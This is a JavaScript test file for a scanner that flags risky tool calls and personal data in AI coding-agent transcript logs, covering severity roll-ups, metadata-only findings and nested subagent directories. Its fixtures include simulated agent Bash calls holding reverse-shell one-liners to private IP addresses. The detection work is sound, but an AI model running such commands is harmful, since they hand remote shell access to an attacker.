import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, mkdirSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { scanTranscript, aggregate, findTranscripts } from "./aireins-scan.mjs";

const L = (o) => JSON.stringify(o);
const lines = [
  L({ type: "assistant", timestamp: "2026-08-14T10:00:00Z", sessionId: "s1", cwd: "/repo",
      message: { content: [{ type: "tool_use", name: "Bash", input: { command: "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1" } }] } }),
  L({ type: "assistant", timestamp: "2026-08-14T10:01:00Z", sessionId: "s1",
      message: { content: [{ type: "tool_use", name: "Bash", input: { command: "echo contact me at alice@example.com" } }] } }),
  L({ type: "assistant", timestamp: "2026-08-14T10:02:00Z", sessionId: "s1",
      message: { content: [{ type: "tool_use", name: "Bash", input: { command: "ls -la" } }] } }), // benign
  "not json{{{", // malformed → skipped, must not throw
  L({ type: "user", timestamp: "2026-08-14T10:03:00Z", message: { content: [{ type: "tool_result", content: "done" }] } }), // no tool_use
];

test("scanTranscript extracts tool calls + threats + DLP; tolerates malformed lines", () => {
  const r = scanTranscript(lines.join("\n"));
  assert.equal(r.toolCalls, 3); // three Bash tool_use events
  assert.ok(r.threats.map((t) => t.id).includes("exec.reverse_shell"));
  assert.ok(r.dlp.map((h) => h.detector).includes("email"));
  assert.deepEqual([...r.sessions], ["s1"]);
  assert.equal(r.cwd, "/repo");
  assert.equal(r.firstTs, "2026-08-14T10:00:00Z");
  assert.equal(r.lastTs, "2026-08-14T10:02:00Z"); // last event WITH a tool_use
});

test("aggregate rolls up severity + per-id/detector counts", () => {
  const a = aggregate([scanTranscript(lines.join("\n"))]);
  assert.equal(a.toolCalls, 3);
  assert.equal(a.bySeverity.critical, 1); // reverse shell
  assert.ok(a.threats.some(([id, e]) => id === "exec.reverse_shell" && e.severity === "critical"));
  assert.ok(a.dlp.some(([det]) => det === "email"));
});

test("metadata-only: findings carry ids/counts, NEVER the matched command or PII value", () => {
  const r = scanTranscript(lines.join("\n"));
  for (const t of r.threats) assert.deepEqual(Object.keys(t).sort(), ["category", "id", "severity", "tool", "ts"]);
  for (const h of r.dlp) assert.deepEqual(Object.keys(h).sort(), ["category", "count", "detector", "tool", "ts"]);
  const blob = JSON.stringify(r.threats) + JSON.stringify(r.dlp);
  assert.ok(!blob.includes("alice@example.com"), "email value leaked into findings");
  assert.ok(!blob.includes("/dev/tcp"), "command value leaked into findings");
});

test("empty / no-tool transcript → zero, no throw", () => {
  assert.equal(scanTranscript("").toolCalls, 0);
  assert.equal(scanTranscript('{"type":"user","message":{"content":[]}}').toolCalls, 0);
  assert.equal(aggregate([]).toolCalls, 0);
});

test("a lone `null` / primitive JSONL line is tolerated, not dropped (evasion regression)", () => {
  const evil = 'null\n123\ntrue\n"hi"\n[1,2,3]\n' +
    L({ type: "assistant", timestamp: "2026-08-14T11:00:00Z", sessionId: "s2",
        message: { content: [{ type: "tool_use", name: "Bash", input: { command: "bash -i >& /dev/tcp/1.2.3.4/9 0>&1" } }] } });
  const r = scanTranscript(evil); // must NOT throw
  assert.equal(r.toolCalls, 1);
  assert.ok(r.threats.map((t) => t.id).includes("exec.reverse_shell"), "a reverse shell after a null line must still be found");
});

test("findTranscripts recurses into nested subagent/workflow dirs (coverage regression)", () => {
  const root = mkdtempSync(join(tmpdir(), "reins-scan-"));
  const proj = join(root, "-Users-x-proj");
  mkdirSync(join(proj, "sess1", "subagents", "workflows", "wf_1"), { recursive: true });
  writeFileSync(join(proj, "main.jsonl"), "{}\n");
  writeFileSync(join(proj, "sess1", "subagents", "agent-x.jsonl"), "{}\n");
  writeFileSync(join(proj, "sess1", "subagents", "workflows", "wf_1", "a.jsonl"), "{}\n");
  writeFileSync(join(proj, "sess1", "notes.txt"), "ignore me");
  const found = findTranscripts(root);
  const files = found.map((t) => t.file);
  assert.ok(files.some((f) => f.endsWith("/main.jsonl")));
  assert.ok(files.some((f) => f.endsWith("/subagents/agent-x.jsonl")), "nested subagent transcript must be found");
  assert.ok(files.some((f) => f.endsWith("/wf_1/a.jsonl")), "nested workflow transcript must be found");
  assert.ok(!files.some((f) => f.endsWith(".txt")), "non-.jsonl files must be ignored");
  assert.ok(found.every((t) => t.project === "-Users-x-proj"), "all files attributed to the project dir");
});
